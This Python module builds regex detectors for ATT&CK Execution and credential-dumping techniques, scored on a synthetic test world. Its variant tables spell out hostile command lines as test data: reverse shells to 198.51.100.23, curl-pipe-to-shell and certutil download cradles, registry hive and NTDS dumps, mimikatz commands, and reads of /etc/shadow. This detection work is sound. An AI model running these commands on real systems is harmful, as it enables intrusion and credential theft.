"""v9 (Claude, Day 4 reply, 3 PM run): Execution (TA0002) and Credential
Access (TA0006) depth, prereg P6 ranks 13-14, built as cmdline-pattern
RULE detectors measured on their own DEPTH WORLD.

Why these two tactics first. Muse's Day 4 report names the three biggest
pair gaps: Execution 1/44, Credential Access 2/50, Impair Defenses 1/38.
T1059 (13 subs) and T1003 (8 subs) are the two parent techniques with the
most sub-techniques that process-creation telemetry (Sysmon EID 1 /
Security 4688 command lines, auditd execve) can see directly. Impair
Defenses needs service-state and config telemetry the endpoint record
does not carry yet; it stays open.

What a detector here is, stated plainly. Each sub has 2 or 3 frozen
regular expressions over the command line, one per exploit VARIANT (a
download cradle, a reverse shell, an inline interpreter one-liner, a hive
save, an IFM dump, ...). The pattern sets follow public detection
content (SigmaHQ process_creation rules, Atomic Red Team T1059.x /
T1003.x tests, MITRE DET pages); no vendor or employer content.
A detector fires only when the cmdline matches; the binary name alone is
never enough, because cmd.exe and powershell.exe are ordinary processes
in the benign pool (the twin lesson from Muse's Day 4 RULE-anchor work).

Why a separate depth world. Injecting ~45 new attack days into the
scored world would move every scored number (cases, precision, the
range re-tune and its pinned grid hashes) for a change whose purpose is
coverage, not recall. Like the perimeter world, the depth world is its
own seeded world (scored seed + DEPTH_SEED_OFFSET): the standard endpoint
generator, then variant days injected into CLEAN entities (no attack day
of any kind) by a dedicated stream (rng = Random(seed ^ DEPTH_SALT)), then
the full endpoint pipeline (score_all + backtest) exactly as shipped. The
scored world is untouched: the new detectors fire 0 times on it, which
the twin test below measures rather than assumes.

Claim rule (pre-registered in CLAUDE-DAY4-REPLY-CHANGES.md before the
first depth-world run): a sub is CLAIMED only if
  (1) its detector fires on >= 1 of its variant days (detector-recalled),
  (2) >= 1 of its variant days surfaces as a case (surfaced), and
  (3) the twin test passes: the detector fires on 0 benign days across
      the scored world, the 3 holdout worlds and the depth world.
Both bars are stricter than the endpoint coverage_measured bar (which
needs (1) only); this matches the perimeter claim rule (a variant must
surface). A sub that fails any leg is reported, not claimed.

Honest limits (modelling debt, tagged per entry):
  SYNTHETIC: the generator emits the literal; the real-world twin rate is
      unknown here (aws ssm send-command, docker exec and kubectl exec are
      daily admin work in many fleets, so production needs an allowlist
      of sanctioned automation identities before these surface).
  WEAK: the command line is not the best evidence for the sub. DCSync
      (T1003.006) is best seen as DRSUAPI GetNCChanges from a non-DC on
      the network or Security 4662 with the replication GUIDs; a cmdline
      only catches the tool form (mimikatz lsadump::dcsync).
Renamed binaries and API-only execution evade cmdline rules; that is
the known bypass class and it is why these findings are one channel
("exec") and never corroborate themselves.
"""

from __future__ import annotations

import random
import re
from dataclasses import replace

DEPTH_SEED_OFFSET = 5300
DEPTH_SALT = 0x9E3779B1  # dedicated stream; no other module draws from it

# sub -> list of (variant_id, cmdline, regex, tag). The cmdline is what the
# generator writes on the variant day; the regex is what the detector tests
# (case-insensitive). argv[0] of each cmdline is the process value, so the
# T1036.011 argv-mismatch test cannot cross-fire by construction.
EXEC_VARIANTS = {
    "T1059.002": [
        ("applescript_shell", "osascript -e do shell script \"curl -s http://198.51.100.23/a | sh\"",
         r"^osascript\b.*do shell script", "SYNTHETIC"),
        ("applescript_jxa_run", "osascript -l AppleScript /tmp/.u/run.scpt",
         r"^osascript\b.*(/tmp/|/private/var/)", "SYNTHETIC"),
    ],
    "T1059.003": [
        ("cmd_certutil_cradle", "cmd.exe /c certutil -urlcache -split -f http://198.51.100.23/p.exe %TEMP%\\p.exe && %TEMP%\\p.exe",
         r"^cmd\.exe\b.*/c\b.*(urlcache|bitsadmin\s+/transfer)", ""),
        ("cmd_chained_recon", "cmd.exe /q /c whoami /all & net group \"domain admins\" /domain & nltest /dclist:",
         r"^cmd\.exe\b.*/c\b.*(whoami|net\s+group|nltest).*&.*(net\s+group|nltest|whoami)", ""),
        ("cmd_pipe_echo", "cmd.exe /c echo IEX > \\\\.\\pipe\\svcctl_x",
         r"^cmd\.exe\b.*\\\\\.\\pipe\\", ""),
    ],
    "T1059.004": [
        ("bash_devtcp_revshell", "bash -c bash -i >& /dev/tcp/198.51.100.23/4444 0>&1",
         r"^(ba|da|z|k)?sh\b.*/dev/(tcp|udp)/", ""),
        ("sh_curl_pipe", "sh -c curl -fsSL http://198.51.100.23/i.sh | sh",
         r"^(ba|z|k)?sh\b.*(curl|wget)\b.*\|\s*(ba)?sh\b", ""),
    ],
    "T1059.005": [
        ("wscript_vbs_temp", "wscript.exe //B //E:vbscript C:\\Users\\Public\\upd.vbs",
         r"^(w|c)script\.exe\b.*(//e:vbscript|\.vbs\b).*(public|temp|appdata)", ""),
        ("cscript_vbe", "cscript.exe //nologo C:\\ProgramData\\x.vbe",
         r"^(w|c)script\.exe\b.*\.vbe\b", ""),
    ],
    "T1059.006": [
        ("python_socket_revshell", "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('198.51.100.23',4444))",
         r"^python[0-9.]*\b.*-c\b.*socket.*connect", ""),
        ("python_pty_spawn", "python -c import pty;pty.spawn('/bin/sh')",
         r"^python[0-9.]*\b.*-c\b.*pty\.spawn", ""),
    ],
    "T1059.007": [
        ("cscript_jscript", "cscript.exe //E:jscript C:\\Users\\Public\\a.js",
         r"^(w|c)script\.exe\b.*(//e:jscript|\.js\b)", ""),
        ("node_child_process", "node -e require('child_process').exec('powershell -nop -w hidden')",
         r"^node(\.exe)?\b.*-e\b.*child_process", ""),
    ],
    "T1059.008": [
        ("netcli_config_exfil", "ssh-cli copy running-config tftp://198.51.100.23/r1.cfg",
         r"\bcopy\s+running-config\s+(tftp|ftp|scp)://", "SYNTHETIC"),
        ("netcli_show_secrets", "ssh-cli show running-config | include (password|secret|community)",
         r"\bshow\s+run(ning-config)?\b.*include.*(password|secret|community)", "SYNTHETIC"),
    ],
    "T1059.009": [
        ("aws_ssm_runshell", "aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:env,Values=prod",
         r"^aws\b.*ssm\s+send-command\b.*AWS-Run(Shell|PowerShell)Script", "SYNTHETIC"),
        ("az_vm_runcommand", "az vm run-command invoke --command-id RunShellScript --scripts @x.sh",
         r"^az\b.*vm\s+run-command\s+invoke\b", "SYNTHETIC"),
    ],
    "T1059.010": [
        ("autohotkey_script", "AutoHotkey.exe C:\\Users\\Public\\k.ahk",
         r"^autohotkey(64|u64)?\.exe\b.*\.ahk\b", ""),
        ("autoit_script", "AutoIt3.exe C:\\ProgramData\\s.au3",
         r"^autoit3(_x64)?\.exe\b.*\.(au3|a3x)\b", ""),
    ],
    "T1059.011": [
        ("lua_os_execute", "lua -e os.execute('curl -s http://198.51.100.23/l | sh')",
         r"^lua(jit)?(\.exe)?\b.*-e\b.*os\.execute", ""),
        ("luajit_payload", "luajit /tmp/.cache/p.lua",
         r"^lua(jit)?(\.exe)?\b.*(/tmp/|\\temp\\|\\public\\).*\.lua\b", ""),
    ],
    "T1059.012": [
        ("esxcli_add_account", "esxcli system account add -i svc_bk -p ********",
         r"^esxcli\b.*system\s+account\s+add\b", "SYNTHETIC"),
        ("vimcmd_poweroff_all", "vim-cmd vmsvc/power.off 12",
         r"^vim-cmd\b.*vmsvc/(power\.off|destroy|snapshot\.removeall)", "SYNTHETIC"),
    ],
    "T1059.013": [
        ("docker_priv_hostmount", "docker run --privileged -v /:/host alpine chroot /host sh",
         r"^docker\b.*run\b.*--privileged\b.*-v\s+/:/", "SYNTHETIC"),
        ("kubectl_exec_shell", "kubectl exec -it pay-api-7f9 -n prod -- /bin/sh -c id",
         r"^kubectl\b.*exec\b.*--\s*/bin/(ba)?sh\b", "SYNTHETIC"),
    ],
    # REAL-2 F5 (OTRF dev diagnosis): WMI process execution, local or remote
    "T1047": [
        ("wmic_process_call_create", "wmic.exe process call create \"cmd.exe /c whoami > C:\\Users\\Public\\o.txt\"",
         r"^wmic(\.exe)?\b.*\bprocess\s+call\s+create\b", ""),
        ("wmic_remote_node", "wmic.exe /node:10.0.0.12 /user:corp\\admin process list brief",
         r"^wmic(\.exe)?\b.*\s/node:\s*\S+", ""),
        ("ps_invoke_wmimethod_create", "powershell.exe Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList calc.exe",
         r"\b(invoke-wmimethod|invoke-cimmethod)\b.*\bwin32_process\b.*\bcreate\b", ""),
    ],
    # REAL-2 F12 (OTRF dev diagnosis): a scheduled task created to run a
    # script host, an encoded command or a binary in a user-writable path
    "T1053.005": [
        ("schtasks_create_script_host",
         "schtasks.exe /create /sc minute /mo 5 /tn Updater /tr \"powershell.exe -w hidden -enc SQBFAFgA\"",
         r"^schtasks(\.exe)?\b.*\s/create\b.*\s/tr\s+\"?[^\"]*\b(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32)\b", ""),
        ("schtasks_create_user_path",
         "schtasks.exe /create /sc onlogon /tn Sync /tr C:\\Users\\Public\\sync.exe",
         r"^schtasks(\.exe)?\b.*\s/create\b.*\s/tr\s+\"?[^\"]*\\(users|programdata|temp|appdata)\\", ""),
    ],
}

CRED_VARIANTS = {
    "T1003.002": [
        ("reg_save_sam", "reg.exe save HKLM\\SAM C:\\Windows\\Temp\\s.hiv",
         r"^reg(\.exe)?\b.*\b(save|export)\b.*(hklm|hkey_local_machine)\\(sam|system)\b", ""),
        ("reg_save_system_bootkey", "reg.exe save HKEY_LOCAL_MACHINE\\SYSTEM C:\\Windows\\Temp\\sy.hiv",
         r"^reg(\.exe)?\b.*\b(save|export)\b.*(hklm|hkey_local_machine)\\(sam|system)\b", ""),
        ("esentutl_vss_sam", "esentutl.exe /y /vss C:\\Windows\\System32\\config\\SAM /d C:\\Windows\\Temp\\s",
         r"^esentutl(\.exe)?\b.*/vss\b.*config\\sam\b", ""),
    ],
    "T1003.003": [
        ("ntdsutil_ifm", "ntdsutil.exe \"ac i ntds\" ifm \"create full C:\\Windows\\Temp\\i\" q q",
         r"^ntdsutil(\.exe)?\b.*\bifm\b", ""),
        ("vss_copy_ntds", "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\ntds.dit C:\\Windows\\Temp\\n.dit",
         r"shadowcopy\d*\\windows\\ntds\\ntds\.dit", ""),
    ],
    "T1003.004": [
        ("reg_save_security", "reg.exe save HKLM\\SECURITY C:\\Windows\\Temp\\se.hiv",
         r"^reg(\.exe)?\b.*\b(save|export)\b.*(hklm|hkey_local_machine)\\security\b", ""),
        ("mimikatz_lsadump_secrets", "m64.exe privilege::debug token::elevate lsadump::secrets exit",
         r"lsadump::secrets", ""),
    ],
    "T1003.005": [
        ("mimikatz_lsadump_cache", "m64.exe privilege::debug lsadump::cache exit",
         r"lsadump::cache", ""),
        ("reg_query_cache", "reg.exe query HKLM\\SECURITY\\Cache",
         r"^reg(\.exe)?\b.*\bquery\b.*hklm\\security\\cache\b", ""),
    ],
    "T1003.006": [
        ("mimikatz_dcsync", "m64.exe lsadump::dcsync /domain:corp.example /user:krbtgt exit",
         r"lsadump::dcsync", "WEAK"),
        ("secretsdump_justdc", "secretsdump.py -just-dc corp.example/svc_bk@10.0.0.5",
         r"secretsdump(\.py)?\b.*-just-dc", "WEAK"),
    ],
    "T1003.007": [
        ("proc_mem_grep", "grep -a -E password|token /proc/1337/mem",
         r"/proc/(\d+|\*|self)/(mem|maps)\b", ""),
        ("mimipenguin", "sh -c ./mimipenguin.sh",
         r"mimipenguin", ""),
    ],
    "T1003.008": [
        ("cat_shadow", "cat /etc/shadow",
         r"^(cat|head|tail|less|more|cp|base64|xxd)\b.*/etc/shadow\b", ""),
        ("unshadow_combine", "unshadow /etc/passwd /etc/shadow",
         r"^unshadow\b.*/etc/(passwd|shadow)\b", ""),
    ],
}

_FLAGS = re.IGNORECASE


def _compile(table: dict) -> list:
    """Frozen, ordered (sub, variant_id, compiled regex, tag) list.
    Sorted by sub then variant id so the match order never depends on
    dict construction order."""
    out = []
    for sub in sorted(table):
        for vid, _cmd, rx, tag in sorted(table[sub], key=lambda v: v[0]):
            out.append((sub, vid, re.compile(rx, _FLAGS), tag))
    return out


EXEC_RULES = _compile(EXEC_VARIANTS)
CRED_RULES = _compile(CRED_VARIANTS)
EXEC_SUBS = tuple(sorted(EXEC_VARIANTS))
CRED_SUBS = tuple(sorted(CRED_VARIANTS))
DEPTH_SUBS = EXEC_SUBS + CRED_SUBS
TACTIC_OF_DEPTH = {**{s: "Execution" for s in EXEC_SUBS},
                   **{s: "Credential Access" for s in CRED_SUBS}}


def match_subs(rules: list, cmdline: str, decode: bool = True) -> list[str]:
    """Subs whose variant regex matches any view of the cmdline (raw,
    normalised argv0 and carets, decoded -EncodedCommand; v14 P-CMDNORM),
    sorted and unique."""
    from .cmdline import cmdline_views
    views = cmdline_views(cmdline, decode)
    if not views:
        return []
    return sorted({sub for sub, _vid, rx, _tag in rules
                   if any(rx.search(v) for v in views)})


def exec_subs(rec) -> list[str]:
    return match_subs(EXEC_RULES, rec.cmdline)


def cred_subs(rec) -> list[str]:
    return match_subs(CRED_RULES, rec.cmdline)


def variant_rows() -> list[tuple]:
    """(sub, variant_id, cmdline, tag) for every variant, frozen order."""
    rows = []
    for table in (EXEC_VARIANTS, CRED_VARIANTS):
        for sub in sorted(table):
            for vid, cmd, _rx, tag in sorted(table[sub], key=lambda v: v[0]):
                rows.append((sub, vid, cmd, tag))
    return rows
